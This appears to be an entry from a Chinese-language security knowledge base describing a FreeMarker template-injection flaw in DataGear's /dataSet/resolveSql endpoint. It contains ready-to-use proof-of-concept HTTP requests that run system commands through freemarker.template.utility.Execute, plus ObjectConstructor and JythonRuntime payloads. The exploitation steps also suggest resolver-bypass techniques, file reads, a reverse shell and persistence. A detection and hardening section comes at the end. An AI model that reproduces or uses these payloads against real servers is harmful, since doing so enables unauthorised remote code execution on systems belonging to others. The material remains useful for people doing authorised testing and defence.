---
id: web-generic-ssti-datagear-resolvesql-sql-freemarker-rce
title: DataGear /dataSet/resolveSql 把 SQL 语句当 FreeMarker 模板渲染：${7*7} 探测与 ?new Execute 命令执行
type: scenario
domain: web
path: web/java/component
technique: datagear-resolvesql-sql-freemarker-ssti
tags:
- web
- java
- datagear
- freemarker
- ssti
- rce
- sql
- template-injection
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-11'
verification:
  verified_by: V1059
  verified_at: '2026-12-11T02:47:18+08:00'
  notes: 已对照原文全文与11张图核对：/dataSet/resolveSql 将sql当FreeMarker模板，${7*7}返回49，?new Execute回显whoami；调用链、PoC与原文一致；原文未明确受影响版本故未填；dedup与JimuReport卡为不同产品入口，保留并列
url: /docs/web/java/component/web-generic-ssti-datagear-resolvesql-sql-freemarker-rce/
draft: false
kb_aliases:
- DataGear 模板注入
- DataGear resolveSql SSTI
- DataGear FreeMarker RCE
- DataSetFmkTemplateResolvers
- SQL 语句当模板
- freemarker.template.utility.Execute
---

## 一句话结论

DataGear 的 `POST /dataSet/resolveSql` 把请求 JSON 中的 `sql` 字符串直接当作 FreeMarker 模板内容交给引擎渲染（`DataSetFmkTemplateResolvers.SQL.resolve` → `configuration.getTemplate(template)` → `template.process`），提交 `{"sql":"${7*7}"}` 即返回 `49`；把 `?new()` 实例化 `freemarker.template.utility.Execute` 的 payload 放进 `sql`，渲染阶段就会执行任意系统命令并随响应回显。

## 原理

- DataGear 的 SQL 数据集支持在 SQL 中写 FreeMarker 表达式做动态参数，因此 `resolveSql` 接口的设计是：先渲染 SQL 模板，再把渲染结果作为最终 SQL。
- 调用链（原文源码）：`DataSetController.resolveSql` 用 `@RequestBody ResolveSqlParam` 接收 `sql`，调用 `resolveSqlTemplate`；后者构造 `DataSetQuery` 后执行 `DataSetFmkTemplateResolvers.SQL.resolve(source, new TemplateContext(...))`。
- `resolve` 内部为 `Template templateObj = this.configuration.getTemplate(template); templateObj.process(values, out);`——用户提交的 SQL 字符串被当作**模板源码**，而不是被绑定的参数值；FreeMarker 的 `visit` 循环逐个解析 `TemplateElement`，`${...}` 表达式在服务端被求值，结果写回响应。
- FreeMarker `?new()` 是实例化内建函数：按类名创建实现 `TemplateModel` 的对象。未启用 `SAFER_RESOLVER`/`ALLOWS_NOTHING_RESOLVER` 时，`freemarker.template.utility.Execute` 可直接使用——其 `exec(List)` 调用 `Runtime.getRuntime().exec(String)` 并读取进程输出，命令结果因此能被渲染回显。
- 同类危险类：`ObjectConstructor` 用 `ClassUtil.forName` + `BeansWrapper.newInstance` 按类名与参数构造任意对象；`JythonRuntime` 的 `Writer.flush/close` 会触发 `interpretBuffer` 把缓冲内容作为 Python 代码 `exec`。`?api` 内建函数自 2.3.22 起默认关闭（`api_builtin_enabled=false`），开启时可用 `object?api.class.getClassLoader()` 等反射链。
- 根本问题：业务把“用户可控字符串”当成模板源码求值，混淆了模板（代码）与数据；只要接口把外部输入送进 `getTemplate`/`process`，就等于把模板引擎的全部内建能力暴露给外部。
- 命令在模板渲染阶段执行，`resolveSql` 只返回渲染结果，不依赖 SQL 真正查询数据库（原文 `${7*7}` 即返回 `49`）。

## 触发条件

- 目标 DataGear 暴露 `/dataSet/resolveSql`，请求体为 JSON（`{"sql":"...","paramValues":...,"dataSetParams":...}`）。
- 原文复现请求仅携带匿名会话 Cookie（`USER_ID_ANONYMOUS`）即成功；若站点关闭匿名访问，则需要任意能访问该功能的会话。
- FreeMarker 未配置为 `ALLOWS_NOTHING_RESOLVER`，且 DataGear 默认的 `TemplateClassResolver` 未拦截 `freemarker.template.utility.Execute`（原文环境 `?new` 可用）。
- 目标进程允许执行系统命令（无 SecurityManager/容器级命令限制）。

## 利用步骤

1. 确认 `/dataSet/resolveSql` 可访问，先发 `{"sql":"${7*7}"}`，响应为 `49` 说明 SQL 被当作模板求值。
2. 发送 `?new()` 命令执行 payload（注意 JSON 中引号转义）：`<#assign value='freemarker.template.utility.Execute'?new()>${value('whoami')}`。
3. 响应直接回显命令输出；替换 `whoami` 为任意命令。
4. 备选：`ObjectConstructor` 构造 `java.lang.ProcessBuilder` 并 `start()`；`JythonRuntime` 执行 Python；若 `?api` 开启，用 `object?api.class.getClassLoader()` 加载恶意类。
5. 需要稳定回显/持久化时，把命令输出写入 Web 可访问目录或反弹 shell。

## PoC

探测：

```http
POST /dataSet/resolveSql HTTP/1.1
Host: 127.0.0.1:50401
Content-Type: application/json

{"sql":"${7*7}"}
```

响应体为 `49`。

命令执行：

```http
POST /dataSet/resolveSql HTTP/1.1
Host: 127.0.0.1:50401
Content-Type: application/json

{"sql":"<#assign value='freemarker.template.utility.Execute'?new()>${value('whoami')}"}
```

响应体为命令输出（如 `hostname\user`）。

其他 FreeMarker 危险类（按目标 classpath/依赖可用性选择）：

```html
<#assign value="freemarker.template.utility.ObjectConstructor"?new()>${value("java.lang.ProcessBuilder","calc").start()}
<#assign value="freemarker.template.utility.JythonRuntime"?new()><@value>import os;os.system("calc")</#value>
```

## 变体与关联

- 变体：FreeMarker 启用 `SAFER_RESOLVER`（2.3.19+ 拦截 Execute/ObjectConstructor/JythonRuntime）时，改用第三方 `TemplateMethodModel` 实现类、静态初始化块或 `ProtectionDomain.getClassLoader` 等绕过（见库内 FreeMarker SAFER_RESOLVER 绕过卡）。
- 变体：`?api` 开启时可用 `uri?api.create("file:///etc/passwd").toURL().openConnection()` 读取文件或加载类。
- 关联：MCMS/FastCMS 等“后台写 .ftl 模板再渲染”的产品卡（入口是模板文件写入，本卡入口是接口参数直接作为模板源码）；Beetl getTemplate 业务参数拼接、Thymeleaf process 用户输入模板等“用户输入当模板”的同类 sink。
- 边界：站点关闭匿名且无法取得会话、接口被移除、FreeMarker 配置 `ALLOWS_NOTHING_RESOLVER` 或沙箱受限时，利用不成立；`JythonRuntime` 需要 classpath 中存在 Jython 依赖。

## 检测与防御

- 检测：`/dataSet/resolveSql` 的 `sql` 字段出现 `${`、`<#assign`、`?new`、`freemarker.template.utility`；响应体出现算术结果、命令输出或异常堆栈；同一会话高频提交模板特征串。
- 防御：不要把用户输入作为模板源码；动态 SQL 使用固定模板 + 预定义参数绑定（`${paramName}` 仅引用服务端预置值），模板源码始终由服务端固定。
- 加固：FreeMarker 配置 `TemplateClassResolver.ALLOWS_NOTHING_RESOLVER`，禁用 `api_builtin_enabled`；`resolveSql` 接口加认证授权与输入白名单校验；服务以最小权限运行并限制命令执行。
- 响应：发现可疑请求时排查模板解析日志与进程创建记录，清理写入的文件与持久化项。
